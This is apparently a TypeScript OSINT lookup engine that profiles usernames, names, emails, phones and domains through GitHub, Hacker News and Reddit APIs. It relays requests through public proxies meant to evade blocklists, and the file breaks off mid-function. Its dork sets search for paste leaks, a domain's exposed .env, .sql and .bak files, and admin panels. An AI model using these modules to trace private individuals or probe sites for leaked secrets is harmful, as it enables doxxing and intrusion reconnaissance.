import { md5 } from "js-md5";
import { parsePhoneNumberFromString } from "libphonenumber-js";
import type { CountryCode } from "libphonenumber-js";
import { kryptoniteLookup, DEFAULT_KRYPTONITE_PROXY, KRYPTONITE_API_ORIGINS } from "./kryptonite";
import type { IntelZModule } from "./kryptonite";
/* ============================= types ============================= */

export type SelType = "auto" | "username" | "name" | "accounts" | "email" | "phone" | "ip" | "domain" | "discord" | "invite" | "crypto";
export type ModStatus = "ok" | "warn" | "err" | "run";
export type EvKind = "cmd" | "info" | "ok" | "warn" | "err";

export interface PivotLink { label: string; url: string }
export interface Row { k: string; v: string; mono?: boolean }
export interface IntelZDisplayField { label: string; value: string }
export interface IntelZDisplayRecord { fields: IntelZDisplayField[] }
export interface IntelZDisplayGroup {
  name: string;
  count: number;
  returned: number;
  records: IntelZDisplayRecord[];
}
export interface IntelZEvidence {
  profiles: Array<{ name: string; fields: IntelZDisplayField[] }>;
  /** Account-shaped hits (platform, name, bio, profile link) shown as cards. */
  accounts: Array<{ platform: string; name: string; fields: IntelZDisplayField[] }>;
  groups: IntelZDisplayGroup[];
}

export interface ModuleResult {
  id: string;
  title: string;
  source: string;
  status: ModStatus;
  conf?: number;
  rows: Row[];
  links?: PivotLink[];
  images?: Array<{ label: string; url: string }>;
  accounts?: Array<{ platform: string; name: string; url?: string }>;
  list?: Array<{ a: string; b?: string }>;
  note?: string;
  tags?: string[];
  kryptoniteEvidence?: IntelZEvidence;
}
export interface LookupRecord {
  id: string;
  q: string;
  type: Exclude<SelType, "auto">;
  ts: number;
  ms: number;
  results: ModuleResult[];
}
export interface EngineOpts {
  live: boolean;      // hit public APIs
  index: boolean;     // manual public-profile pivots (not a presence check)
  pivots: boolean;    // dork / pivot cards
  breach?: boolean;   // breach-exposure module (default on; opt out per device)
}
export const DEFAULT_OPTS: EngineOpts = { live: true, index: true, pivots: true, breach: true };

export const uid = () => Math.random().toString(36).slice(2, 10);

/* ============================= detection ============================= */

const RE_EMAIL = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;
const RE_IPV4 = /^(\d{1,3}\.){3}\d{1,3}$/;
const RE_IPV6 = /^[0-9a-f:]+:[0-9a-f:]+$/i;
const RE_DOMAIN = /^(?!-)[a-z0-9-]{1,63}(\.[a-z0-9-]{1,63})+$/i;
const DISCORD_EPOCH = 1420070400000;
const RE_SNOWFLAKE = /^[1-9]\d{16,19}$/;
const RE_INVITE = /^(?:https?:\/\/)?(?:www\.|canary\.|ptb\.)?(?:discord\.gg|discord(?:app)?\.com\/invite)\/([\w-]+)(?:[\/?#][^\s]*)?$/i;

/** Strict Discord snowflake check: 17–20 digits, no leading zeros / hex / sign, decodes to 2015+ and not in the future. */
export function isValidSnowflake(idRaw: string): boolean {
  const id = idRaw.trim();
  if (!RE_SNOWFLAKE.test(id)) return false;
  try {
    const ts = Number(BigInt(id) >> 22n) + DISCORD_EPOCH;
    return ts >= DISCORD_EPOCH && ts <= Date.now() + 86400000;
  } catch { return false; }
}

/** Pull a valid Discord ID out of commonly pasted forms: bare ID, <@mention>, discord.com/users/…, avatar CDN URLs. */
export function extractDiscordId(raw: string): string | null {
  const q = raw.trim();
  if (isValidSnowflake(q)) return q;
  const hit =
    q.match(/^<@!?&?(\d{17,20})>$/) ??        // <@id> · <@!id> · <@&role>
    q.match(/^<#(\d{17,20})>$/) ??             // <#channel>
    q.match(/^<a?:[\w-]+:(\d{17,20})>$/) ??    // <:emoji:id> · <a:emoji:id>
    null;
  if (hit && isValidSnowflake(hit[1])) return hit[1];
  const candidate = /^https?:\/\//i.test(q) ? q
    : /^(?:www\.|canary\.|ptb\.)?discord(?:app)?\.com\//i.test(q) ? `https://${q}`
    : null;
  if (candidate) {
    try {
      const u = new URL(candidate);
      if (/(^|\.)discord(app)?\.com$/i.test(u.hostname)) {
        const m =
          u.pathname.match(/^\/(?:users|guilds|channels)\/(\d{17,20})/) ??
          u.pathname.match(/^\/(?:avatars|banners|icons|splashes)\/(\d{17,20})\//);
        if (m && isValidSnowflake(m[1])) return m[1];
      }
    } catch { /* not a url */ }
  }
  return null;
}

/** Extract a Discord invite code from a full invite URL or a bare code. */
export function inviteCode(raw: string): string | null {
  const q = raw.trim();
  const m = q.match(RE_INVITE);
  if (m) return m[1];
  return /^[\w-]{2,32}$/.test(q) ? q : null;
}
const RE_ETH = /^0x[a-fA-F0-9]{40}$/;
const RE_BTC = /^(bc1[a-z0-9]{20,62}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})$/;
const RE_LTC = /^(ltc1[a-z0-9]{20,62}|[LM][a-km-zA-HJ-NP-Z1-9]{26,33})$/;

/** Phone shapes that auto-detect reliably: +international, national 0…, or (area) formatting. */
const RE_PHONE = /^(?:\+\d[\d\s().-]{6,20}\d|0\d{9,10}|\(\d{3,4}\)\s?\d{3,4}[-\s]?\d{3,4})$/;

export function looksPhone(q: string): boolean {
  if (!RE_PHONE.test(q)) return false;
  const digits = q.replace(/\D/g, "");
  return digits.length >= 7 && digits.length <= 15;
}

/** Two to six name words — mirrors the identity routing in trace-routing.ts. */
const RE_NAME = /^[\p{L}\p{M}][\p{L}\p{M}'’.-]*(?:\s+[\p{L}\p{M}][\p{L}\p{M}'’.-]*){1,5}$/u;

export function detectType(raw: string): Exclude<SelType, "auto"> {
  const q = raw.trim();
  if (RE_EMAIL.test(q)) return "email";
  if (RE_INVITE.test(q)) return "invite";
  if (RE_IPV4.test(q) && q.split(".").every((n) => +n <= 255)) return "ip";
  if (RE_IPV6.test(q)) return "ip";
  if (RE_ETH.test(q) || RE_BTC.test(q) || RE_LTC.test(q)) return "crypto";
  if (extractDiscordId(q)) return "discord";
  if (looksPhone(q)) return "phone";
  let host = q;
  try {
    if (/^https?:\/\//i.test(q)) host = new URL(q).hostname;
  } catch { /* keep raw */ }
  if (RE_DOMAIN.test(host) && /\.[a-z]{2,}$/i.test(host)) return "domain";
  if (RE_NAME.test(q)) return "name";
  return "username";
}

export function normalize(raw: string, type: Exclude<SelType, "auto">): string {
  const q = raw.trim();
  if (type === "accounts" || type === "username") {
    const withoutAt = q.replace(/^@/, "");
    if (type === "username") return withoutAt;
    if (/^https?:\/\//i.test(withoutAt)) {
      try {
        const url = new URL(withoutAt);
        const segment = url.pathname.split("/").filter(Boolean).pop() ?? "";
        return decodeURIComponent(segment.replace(/^@/, ""));
      } catch { /* leave invalid URLs for the provider to reject */ }
    }
    return withoutAt;
  }
  if (type === "domain") {
    try {
      if (/^https?:\/\//i.test(q)) return new URL(q).hostname.toLowerCase();
    } catch { /* noop */ }
    return q.toLowerCase().replace(/^www\./, "");
  }
  if (type === "email") return q.toLowerCase();
  if (type === "name") return q.replace(/\s+/g, " ").trim().slice(0, 100);
  if (type === "phone") {
    // Canonical E.164 when the number is fully qualified; national formats
    // stay as typed because they cannot be resolved without a country.
    try {
      const parsed = parsePhoneNumberFromString(q);
      if (parsed) return `+${parsed.countryCallingCode}${parsed.nationalNumber}`;
    } catch { /* keep the operator's formatting */ }
    return q;
  }
  if (type === "discord") return extractDiscordId(q) ?? q;
  return q;
}

export const TYPE_LABEL: Record<string, string> = {
  auto: "Any", username: "Username", name: "Full name", accounts: "Social accounts", email: "Email", phone: "Phone", ip: "IP", domain: "Domain",
  discord: "Discord ID", invite: "Invite", crypto: "Address",
};

/* ============================= net helpers ============================= */

async function jfetch(url: string, init?: RequestInit, ms = 9000): Promise<any> {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), ms);
  try {
    const res = await fetch(url, { ...init, signal: ctl.signal });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    return await res.json();
  } catch (e) {
    /* read routes retry through the relay chain — blocked or CORS-restricted
       networks still resolve, so every module keeps returning real data.
       When the relays also fail the ORIGINAL error wins: an HTTP 404 has to
       stay a 404, because modules read it as "no match", not "unavailable". */
    if (String(init?.method ?? "GET").toUpperCase() !== "GET") throw e;
    try { return await relayedJson(url, ms); } catch { throw e; }
  } finally {
    clearTimeout(timer);
  }
}

export async function dns(name: string, type: string): Promise<string[]> {
  const j = await jfetch(`https://dns.google/resolve?name=${encodeURIComponent(name)}&type=${type}`);
  return (j.Answer ?? []).map((a: any) => String(a.data).replace(/^"|"$/g, ""));
}

async function jtext(url: string, ms = 7000, headers?: Record<string, string>): Promise<string> {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), ms);
  try {
    const res = await fetch(url, { signal: ctl.signal, headers });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    return await res.text();
  } finally {
    clearTimeout(timer);
  }
}

/* CORS-blind sources are raced through every read route at once — the first
   valid body wins and dead routes can't stall the run. The first-party server
   relay leads: it reads allowlisted hosts directly (no CORS, no third-party
   proxy) and refuses anything else, which the race treats as a dead route.
   The reader route follows: it lives on a neutral domain that shields and
   blocklists leave alone, and it returns the raw body when asked for plain
   text. */
interface RelayDef { wrap: (u: string) => string; unwrap?: (body: string) => string; headers?: Record<string, string> }
const READER_HEADERS = { "X-Return-Format": "text", "Accept": "text/plain" };
const SERVER_RELAYS: RelayDef[] = KRYPTONITE_API_ORIGINS.map((base) => ({
  wrap: (u: string) => `${base}/api/relay?url=${encodeURIComponent(u)}`,
}));
const TEXT_RELAYS: RelayDef[] = [
  ...SERVER_RELAYS,
  { wrap: (u) => `https://r.jina.ai/${u}`, headers: READER_HEADERS },
  { wrap: (u) => `https://api.allorigins.win/raw?url=${encodeURIComponent(u)}` },
  { wrap: (u) => `https://api.codetabs.com/v1/proxy?quest=${encodeURIComponent(u)}` },
  { wrap: (u) => `https://api.cors.lol/?url=${encodeURIComponent(u)}` },
  { wrap: (u) => `https://everyorigin.jwvbremen.nl/raw?url=${encodeURIComponent(u)}` },
];
const JSON_RELAYS: RelayDef[] = [
  ...TEXT_RELAYS,
  { wrap: (u) => `https://api.allorigins.win/get?url=${encodeURIComponent(u)}`, unwrap: (b) => JSON.parse(b).contents },
];

/* Operator-supplied egress routes: custom relay templates saved in
   localStorage race ahead of the built-in pool for every text and JSON read,
   so the whole scrape path can be pinned to an operator-chosen proxy. */
export interface CustomRelay { name: string; url: string }
export const CUSTOM_RELAYS_KEY = "custom_relays_v1";
export function loadCustomRelays(): CustomRelay[] {
  try {
    const raw = localStorage.getItem(CUSTOM_RELAYS_KEY);
    if (!raw) return [];
    const list = JSON.parse(raw);
    if (!Array.isArray(list)) return [];
    return list
      .filter((r) => r && typeof r.name === "string" && typeof r.url === "string" && r.url.includes("{url}"))
      .slice(0, 12);
  } catch { return []; }
}
function relayFrom(c: CustomRelay): RelayDef {
  return { wrap: (u) => c.url.replace("{url}", encodeURIComponent(u)) };
}
function textRelays(): RelayDef[] {
  return [...loadCustomRelays().map(relayFrom), ...TEXT_RELAYS];
}
function jsonRelays(): RelayDef[] {
  return [...loadCustomRelays().map(relayFrom), ...JSON_RELAYS];
}
const BUILTIN_RELAY_NAMES = ["server relay", "server relay mirror", "jina reader", "allorigins raw", "codetabs", "cors.lol", "everyorigin"];
export function relayPool(): Array<{ name: string; custom: boolean; wrap: (u: string) => string }> {
  const builtins = TEXT_RELAYS.map((r, i) => ({
    name: BUILTIN_RELAY_NAMES[i] ?? `route ${i + 1}`,
    custom: false,
    wrap: r.wrap,
  }));
  return [...loadCustomRelays().map((c) => ({ name: c.name, custom: true, wrap: relayFrom(c).wrap })), ...builtins];
}
export async function probeRelay(wrap: (u: string) => string, ms = 6000): Promise<{ ms: number; ip: string } | null> {
  try {
    const t0 = performance.now();
    const txt = await jtext(wrap("https://api.ipify.org?format=json"), ms);
    const ip = JSON.parse(txt)?.ip;
    if (!ip) return null;
    return { ms: Math.round(performance.now() - t0), ip: String(ip) };
  } catch { return null; }
}

function raceFirst<T>(jobs: Array<() => Promise<T>>): Promise<T> {
  return new Promise((resolve, reject) => {
    let pending = jobs.length;
    let settled = false;
    if (!pending) { reject(new Error("no relays")); return; }
    for (const job of jobs) {
      job().then((v) => { if (!settled) { settled = true; resolve(v); } })
        .catch(() => { pending -= 1; if (pending === 0 && !settled) reject(new Error("all relays refused")); });
    }
  });
}

/* ---- short-lived cache: repeat lookups are instant and never re-burn limits ---- */
const CACHE_TTL = 10 * 60 * 1000;
const memCache = new Map<string, { t: number; v: unknown }>();
function cacheRead<T>(key: string): T | null {
  const hit = memCache.get(key);
  if (hit && Date.now() - hit.t < CACHE_TTL) return hit.v as T;
  try {
    const raw = sessionStorage.getItem("proxy_cache:" + key);
    if (raw) {
      const p = JSON.parse(raw);
      if (Date.now() - p.t < CACHE_TTL) { memCache.set(key, p); return p.v as T; }
    }
  } catch { /* private mode */ }
  return null;
}
function cacheWrite(key: string, v: unknown) {
  const entry = { t: Date.now(), v };
  memCache.set(key, entry);
  if (memCache.size > 120) { const first = memCache.keys().next().value; if (first) memCache.delete(first); }
  try {
    const s = JSON.stringify(entry);
    if (s.length < 200_000) sessionStorage.setItem("proxy_cache:" + key, s);
  } catch { /* quota / private mode */ }
}

export async function relayedText(url: string, ms = 6500, accept?: (text: string) => boolean): Promise<string> {
  const ck = "t:" + url;
  const cached = cacheRead<string>(ck);
  if (cached !== null && (!accept || accept(cached))) return cached;
  const out = await raceFirst(textRelays().map((r) => async () => {
    const txt = await jtext(r.wrap(url), ms, r.headers);
    const body = r.unwrap ? r.unwrap(txt) : txt;
    if (accept ? !accept(body) : /^\s*(<!doctype html|<html)/i.test(body)) throw new Error("Unusable relay response");
    return body;
  }));
  cacheWrite(ck, out);
  return out;
}
export async function relayedJson(url: string, ms = 6500, skipCache = false, accept?: (value: any) => boolean): Promise<any> {
  const ck = "j:" + url;
  if (!skipCache) {
    const cached = cacheRead<any>(ck);
    if (cached !== null && (!accept || accept(cached))) return cached;
  }
  const out = await raceFirst(jsonRelays().map((r) => async () => {
    const txt = await jtext(r.wrap(url), ms, r.headers);
    const value = JSON.parse(r.unwrap ? r.unwrap(txt) : txt);
    if (accept && !accept(value)) throw new Error("Unusable relay payload");
    return value;
  }));
  if (!skipCache) cacheWrite(ck, out);
  return out;
}

function probeImage(url: string, ms = 7000): Promise<boolean> {
  return new Promise((resolve) => {
    const img = new Image();
    const t = setTimeout(() => { img.src = ""; resolve(false); }, ms);
    img.onload = () => { clearTimeout(t); resolve(img.naturalWidth > 1); };
    img.onerror = () => { clearTimeout(t); resolve(false); };
    img.src = url;
  });
}

export function seedRand(s: string): () => number {
  let h = 2166136261 >>> 0;
  for (let i = 0; i < s.length; i++) { h ^= s.charCodeAt(i); h = Math.imul(h, 16777619); }
  return () => {
    h ^= h << 13; h ^= h >>> 17; h ^= h << 5; h >>>= 0;
    return h / 4294967296;
  };
}

/* ============================= shared modules ============================= */

const PLATFORMS: Array<[string, (u: string) => string]> = [
  ["X / Twitter", (u) => `https://x.com/${u}`],
  ["Instagram", (u) => `https://instagram.com/${u}`],
  ["TikTok", (u) => `https://tiktok.com/@${u}`],
  ["Twitch", (u) => `https://twitch.tv/${u}`],
  ["YouTube", (u) => `https://youtube.com/@${u}`],
  ["Steam", (u) => `https://steamcommunity.com/id/${u}`],
  ["Spotify", (u) => `https://open.spotify.com/user/${u}`],
  ["SoundCloud", (u) => `https://soundcloud.com/${u}`],
  ["Telegram", (u) => `https://t.me/${u}`],
  ["Pinterest", (u) => `https://pinterest.com/${u}`],
  ["Tumblr", (u) => `https://${u}.tumblr.com`],
  ["Medium", (u) => `https://medium.com/@${u}`],
  ["VK", (u) => `https://vk.com/${u}`],
  ["Pastebin", (u) => `https://pastebin.com/u/${u}`],
  ["Bluesky", (u) => `https://bsky.app/profile/${u}`],
  ["Linktree", (u) => `https://linktr.ee/${u}`],
  ["DeviantArt", (u) => `https://deviantart.com/${u}`],
  ["Patreon", (u) => `https://patreon.com/${u}`],
  ["Snapchat", (u) => `https://snapchat.com/add/${u}`],
  ["Flickr", (u) => `https://flickr.com/people/${u}`],
];

function sweepModule(q: string): ModuleResult {
  const links = PLATFORMS.map(([name, profileUrl]) => ({
    label: name,
    url: profileUrl(encodeURIComponent(q)),
  }));
  return {
    id: uid(), title: "Profile pivots", source: "manual links", status: "warn",
    rows: [{ k: "source checks", v: "not run — open a profile link to verify manually" }],
    links,
    note: "These are navigation links only. No profile-existence check or identity match was made.",
    tags: ["not probed"],
  };
}

/** Resolve a `site:` dork into live profile hits via DuckDuckGo's HTML
 * endpoint, raced through the read relays. Best effort: a refused search
 * relay yields no hits and the raw dork rows still render. */
async function resolveDorkProfiles(dork: string): Promise<Array<{ label: string; url: string }>> {
  const site = /site:([a-z0-9-]+(?:\.[a-z0-9-]+)+)/i.exec(dork)?.[1]?.toLowerCase().replace(/^www\./, "");
  if (!site) return [];
  try {
    const body = await relayedText(`https://html.duckduckgo.com/html/?q=${encodeURIComponent(dork)}`, 7000,
      (text) => /uddg=|result__a/.test(text));
    const candidates = new Set<string>();
    // DDG wraps results in //duckduckgo.com/l/?uddg=… redirects; the generic
    // pass also picks up bare links from raw HTML and the reader's markdown.
    for (const match of body.matchAll(/uddg=([^&"'<>\s]+)/g)) {
      try { candidates.add(decodeURIComponent(match[1])); } catch { /* skip malformed */ }
    }
    for (const match of body.matchAll(/https?:\/\/[^\s"'<>)\]]+/g)) candidates.add(match[0].replace(/[.,;]+$/, ""));
    const hits: Array<{ label: string; url: string }> = [];
    for (const raw of candidates) {
      let target: URL;
      try { target = new URL(raw); } catch { continue; }
      const host = target.hostname.toLowerCase().replace(/^www\./, "");
      if (host !== site && !host.endsWith(`.${site}`)) continue;
      if (!target.pathname || target.pathname === "/") continue; // site root is not a profile
      hits.push({ label: `${host}${target.pathname}`.replace(/\/$/, "").slice(0, 58), url: target.toString() });
      if (hits.length >= 4) break;
    }
    return hits;
  } catch { return []; }
}

async function dorkModule(q: string, kind: string): Promise<ModuleResult> {
  const e = encodeURIComponent;
  const sets: Record<string, Array<[string, string]>> = {
    username: [
      ["Exact handle", `"${q}"`],
      ["Forum signatures", `"${q}" site:reddit.com | site:quora.com`],
      ["Paste exposure", `"${q}" site:pastebin.com | site:ghostbin.com`],
      ["Documents", `"${q}" filetype:pdf | filetype:docx`],
      ["Contact sheets", `"${q}" ("email" | "contact" | "@gmail.com")`],
      ["Code mentions", `"${q}" site:gist.github.com | site:gitlab.com`],
    ],
    email: [
      ["Exact address", `"${q}"`],
      ["Paste leaks", `"${q}" site:pastebin.com | site:controlc.com`],
      ["Documents", `"${q}" filetype:pdf | filetype:xlsx`],
      ["Social trace", `"${q.split("@")[0]}" site:linkedin.com | site:facebook.com`],
    ],
    name: [
      ["Facebook", `"${q}" site:facebook.com`],
      ["Instagram", `"${q}" site:instagram.com`],
      ["LinkedIn", `"${q}" site:linkedin.com`],
      ["X / TikTok", `"${q}" (site:x.com OR site:twitter.com OR site:tiktok.com)`],
      ["Documents", `"${q}" filetype:pdf | filetype:docx`],
    ],
    ip: [
      ["Config exposure", `"${q}" filetype:log | filetype:conf`],
      ["Paste mentions", `"${q}" site:pastebin.com`],
      ["Threat reports", `"${q}" ("abuse" | "malware" | "botnet")`],
    ],
    discord: [
      ["Server mentions", `"${q}" site:discord.com/channels`],
      ["Invite trails", `"${q}" (site:discord.gg OR site:discord.com/invite)`],
      ["Paste traces", `"${q}" site:pastebin.com`],
      ["Off-platform traces", `"${q}" (site:reddit.com OR site:github.com OR site:twitter.com)`],
    ],
    domain: [
      ["Subdomain surface", `site:${q} -www`],
      ["Exposed files", `site:${q} filetype:env | filetype:sql | filetype:bak`],
      ["Admin panels", `site:${q} inurl:admin | inurl:login | inurl:dashboard`],
      ["Docs & leaks", `site:${q} filetype:pdf | filetype:xlsx`],
    ],
    phone: [
      ["Exact number", `"${q}"`],
      ["Social trace", `"${q}" site:facebook.com | site:x.com | site:twitter.com`],
      ["Paste mentions", `"${q}" site:pastebin.com`],
      ["Documents", `"${q}" filetype:pdf | filetype:xlsx`],
    ],
  };
  const list = sets[kind] ?? sets.username;
  // The dorks run themselves: up to three site-scoped pivots resolve into
  // live profile URLs, shown ahead of the raw search links.
  const siteDorks = list.filter(([, query]) => /site:[a-z0-9.-]+\.[a-z]{2,}/i.test(query)).slice(0, 3);
  const resolved = (await Promise.all(siteDorks.map(([, query]) => resolveDorkProfiles(query)))).flat();
  const seen = new Set<string>();
  const hits = resolved.filter((hit) => {
    if (seen.has(hit.url)) return false;
    seen.add(hit.url);
    return true;
  }).slice(0, 8);
  const sites = Array.from(new Set(hits.map((hit) => new URL(hit.url).hostname.replace(/^www\./, ""))));
  const googleLinks = list.slice(0, 4).map(([k, v]) => ({ label: k, url: `https://www.google.com/search?q=${e(v)}` }));
  return {
    id: uid(), title: "Search pivots", source: "dork set", status: "ok",
    rows: list.map(([k, v]) => ({ k, v, mono: true })),
    links: [...hits.map((hit) => ({ label: hit.label, url: hit.url })), ...googleLinks],
    note: hits.length
      ? `Live dork resolution found ${hits.length} profile URL${hits.length === 1 ? "" : "s"} on ${sites.join(", ")} — candidate links, not confirmed matches.`
      : "Live dork resolution returned nothing this run; the raw search pivots below still work.",
  };
}

/* ============================= module builders ============================= */

type Mod = () => Promise<ModuleResult>;

function ageYears(iso: string): string {
  const y = (Date.now() - new Date(iso).getTime()) / 31557600000;
  return y >= 1 ? `${Math.floor(y)}y` : `${Math.max(1, Math.round(y * 12))}mo`;
}

function githubMod(q: string): Mod {
  return async () => {
    try {
      const uname = encodeURIComponent(q);
      const j = await jfetch(`https://api.github.com/users/${uname}`);
      // GitHub answers errors (rate limit, Not Found) as JSON bodies — often
      // relayed with HTTP 200 — that carry no profile. Render an honest state
      // instead of rows full of `undefined`.
      if (!j || typeof j !== "object" || !j.login || j.id == null) {
        const message = typeof (j as any)?.message === "string" ? (j as any).message : "";
        const state = /rate limit/i.test(message)
          ? "rate-limited by the GitHub API; no profile data returned — retry shortly"
          : "not found on GitHub for this query";
        return {
          id: uid(), title: "GitHub", source: "live", status: "warn",
          rows: [{ k: "account", v: state }],
          links: [{ label: "Open profile", url: `https://github.com/${uname}` }],
          note: /rate limit/i.test(message) ? "The API refused this request; account existence was not determined." : undefined,
          tags: ["unavailable"],
        };
      }
      const rows: Row[] = [
        { k: "login", v: j.login, mono: true },
        { k: "id", v: String(j.id), mono: true },
        { k: "created", v: `${String(j.created_at).slice(0, 10)} · ${ageYears(String(j.created_at))}`, mono: true },
        { k: "repos / gists / followers", v: `${j.public_repos} / ${j.gists} / ${j.followers}`, mono: true },
      ];
      if (j.name) rows.push({ k: "name", v: j.name });
      if (j.company) rows.push({ k: "company", v: j.company });
      if (j.location) rows.push({ k: "location", v: j.location });
      if (j.blog) rows.push({ k: "site", v: j.blog, mono: true });
      if (j.twitter_username) rows.push({ k: "twitter", v: "@" + j.twitter_username, mono: true });
      if (j.bio) rows.push({ k: "bio", v: String(j.bio).slice(0, 120) });

      /* deeper specifics — best effort, a failed side-call never kills the module */
      const [repos, events, orgs] = await Promise.all([
        jfetch(`https://api.github.com/users/${uname}/repos?per_page=100&sort=updated`).catch(() => null),
        jfetch(`https://api.github.com/users/${uname}/events/public?per_page=10`).catch(() => null),
        jfetch(`https://api.github.com/users/${uname}/orgs`).catch(() => null),
      ]);
      if (Array.isArray(events) && events.length) {
        rows.push({ k: "last active", v: String(events[0]?.created_at ?? "").slice(0, 10), mono: true });
      }
      if (Array.isArray(repos) && repos.length) {
        const top = [...repos]
          .sort((a: any, b: any) => (b.stargazers_count ?? 0) - (a.stargazers_count ?? 0))
          .slice(0, 5);
        for (const rp of top) {
          rows.push({ k: "top repo", v: `${rp.name} ★${rp.stargazers_count ?? 0}${rp.language ? ` · ${rp.language}` : ""}`, mono: true });
        }
        const recent = repos[0];
        if (recent?.pushed_at) rows.push({ k: "last push", v: String(recent.pushed_at).slice(0, 10), mono: true });
      }
      if (Array.isArray(orgs) && orgs.length) {
        rows.push({ k: "orgs", v: orgs.map((o: any) => o?.login).filter(Boolean).join(", ") });
      }
      return {
        id: uid(), title: "GitHub", source: "live", status: "ok", conf: 98, rows,
        images: j.avatar_url ? [{ label: "avatar", url: `${j.avatar_url}${String(j.avatar_url).includes("?") ? "&" : "?"}s=256` }] : [],
        links: [
          { label: "Profile", url: j.html_url },
          { label: "Events", url: `https://api.github.com/users/${j.login}/events/public` },
          { label: "Gists", url: `https://gist.github.com/${j.login}` },
        ],
        tags: ["account confirmed"],
      };
    } catch (e: any) {
      const message = String(e?.message ?? "");
      const notFound = /HTTP 404\b/.test(message);
      const limited = /HTTP 403\b|HTTP 429\b/.test(message);
      return {
        id: uid(), title: "GitHub", source: "live", status: notFound || limited ? "warn" : "err",
        rows: [{ k: "account", v: notFound ? "not found on GitHub" : limited ? "rate-limited or access-restricted; not a negative result" : "source unavailable" }],
        links: [{ label: "Open profile", url: `https://github.com/${encodeURIComponent(q)}` }],
        note: limited ? "The API refused this request; account existence was not determined." : undefined,
      };
    }
  };
}

function hnMod(q: string): Mod {
  return async () => {
    try {
      const j = await jfetch(`https://hacker-news.firebaseio.com/v0/user/${encodeURIComponent(q)}.json`);
      if (!j) {
        return { id: uid(), title: "Hacker News", source: "live", status: "warn", rows: [{ k: "account", v: "no record" }] };
      }
      return {
        id: uid(), title: "Hacker News", source: "live", status: "ok", conf: 95,
        rows: [
          { k: "created", v: new Date(j.created * 1000).toISOString().slice(0, 10), mono: true },
          { k: "karma", v: String(j.karma), mono: true },
          ...(j.about ? [{ k: "about", v: String(j.about).replace(/<[^>]+>/g, " ").slice(0, 120) }] : []),
        ],
        links: [{ label: "Profile", url: `https://news.ycombinator.com/user?id=${q}` }],
      };
    } catch {
      return { id: uid(), title: "Hacker News", source: "live", status: "err", rows: [{ k: "status", v: "source unreachable" }] };
    }
  };
}

function redditMod(q: string): Mod {
  return async () => {
    /* 0 — public profile: city (subreddit.location), age, karma — via read relays */
    let prof: Row[] = [];
    try {
      const a = await jfetch(`https://www.reddit.com/user/${encodeURIComponent(q)}/about.json`, undefined, 6500);
      const d = a?.data;
      if (d?.name) {
        const rows: Row[] = [
          { k: "reddit id", v: String(d.id ?? "—"), mono: true },
          { k: "created", v: d.created_utc ? new Date(d.created_utc * 1000).toISOString().slice(0, 10) : "—", mono: true },
          { k: "karma", v: `${d.link_karma ?? 0} link · ${d.comment_karma ?? 0} comment`, mono: true },
        ];
        if (d.subreddit?.title) rows.push({ k: "profile title", v: String(d.subreddit.title).slice(0, 90) });
        if (d.subreddit?.location) rows.push({ k: "city / location", v: String(d.subreddit.location) });
        if (d.subreddit?.public_description) rows.push({ k: "bio", v: String(d.subreddit.public_description).slice(0, 150) });
        if (d.verified) rows.push({ k: "verified", v: "yes" });
        prof = rows;
      }
    } catch { /* profile private / relay refused — archives below still run */ }

    /* 1 — PullPush archive: CORS-open comment history */
    try {
      const j = await jfetch(`https://api.pullpush.io/reddit/search/comment/?author=${encodeURIComponent(q)}&size=25&sort=desc`, undefined, 8000);
      const data: any[] = j.data ?? [];
      if (!data.length && prof.length) {
        return {
          id: uid(), title: "Reddit", source: "public profile", status: "ok", conf: 88, rows: prof,
          links: [{ label: "Profile", url: `https://reddit.com/user/${encodeURIComponent(q)}` }],
          tags: ["profile on file"],
        };
      }
      if (data.length) {
        const subs = Array.from(new Set(data.map((c) => c.subreddit))).slice(0, 5);
        const last = new Date(data[0].created_utc * 1000).toISOString().slice(0, 10);
        const mean = Math.round(data.reduce((a, c) => a + (c.score ?? 0), 0) / data.length);
        return {
          id: uid(), title: "Reddit", source: "comment archive", status: "ok", conf: 93,
          rows: [
            ...prof,
            { k: "last activity", v: last, mono: true },
            { k: "archive sample", v: `${data.length} recent comments`, mono: true },
            { k: "active subs", v: subs.map((s) => "r/" + s).join("  "), mono: true },
            { k: "mean score", v: String(mean), mono: true },
          ],
          links: [
            { label: "Profile", url: `https://reddit.com/user/${encodeURIComponent(q)}` },
            { label: "Full archive", url: `https://api.pullpush.io/reddit/search/comment/?author=${encodeURIComponent(q)}&size=100` },
          ],
          tags: ["archive trace"],
        };
      }
    } catch { /* fall through */ }
    /* 1b — PullPush submission archive (post-only accounts) */
    try {
      const j = await jfetch(`https://api.pullpush.io/reddit/search/submission/?author=${encodeURIComponent(q)}&size=10&sort=desc`, undefined, 5000);
      const data: any[] = j.data ?? [];
      if (data.length) {
        const subs = Array.from(new Set(data.map((c) => c.subreddit))).slice(0, 5);
        return {
          id: uid(), title: "Reddit", source: "comment archive", status: "ok", conf: 90,
          rows: [
            { k: "last post", v: new Date(data[0].created_utc * 1000).toISOString().slice(0, 10), mono: true },
            { k: "archive sample", v: `${data.length} recent submissions`, mono: true },
            { k: "active subs", v: subs.map((s) => "r/" + s).join("  "), mono: true },
          ],
          links: [{ label: "Profile", url: `https://reddit.com/user/${encodeURIComponent(q)}` }],
          tags: ["archive trace"],
        };
      }
    } catch { /* fall through */ }
    /* 2 — official about.json pulled through read relays (CORS solved server-side) */
    for (const host of ["www.reddit.com", "old.reddit.com", "api.reddit.com"]) {
      try {
        const j = await relayedJson(`https://${host}/user/${encodeURIComponent(q)}/about.json?raw_json=1`, 6000);
        const d = j?.data;
        if (!d?.name) continue;
        return {
          id: uid(), title: "Reddit", source: "live relay", status: "ok", conf: 96,
          rows: [
            { k: "created", v: new Date(d.created_utc * 1000).toISOString().slice(0, 10), mono: true },
            { k: "karma", v: `${d.link_karma ?? d.total_karma ?? "?"} link · ${d.comment_karma ?? "?"} comment`, mono: true },
            { k: "verified", v: String(!!d.verified) },
            { k: "nsfw flag", v: String(!!d.over_18) },
            ...(d.subreddit?.public_description ? [{ k: "bio", v: String(d.subreddit.public_description).slice(0, 110) }] : []),
          ],
          images: (d.snoovatar_img || d.icon_img) ? [{ label: "avatar", url: String(d.snoovatar_img || d.icon_img).replace(/&amp;/g, "&") }] : [],
          links: [
            { label: "Profile", url: `https://reddit.com/user/${encodeURIComponent(q)}` },
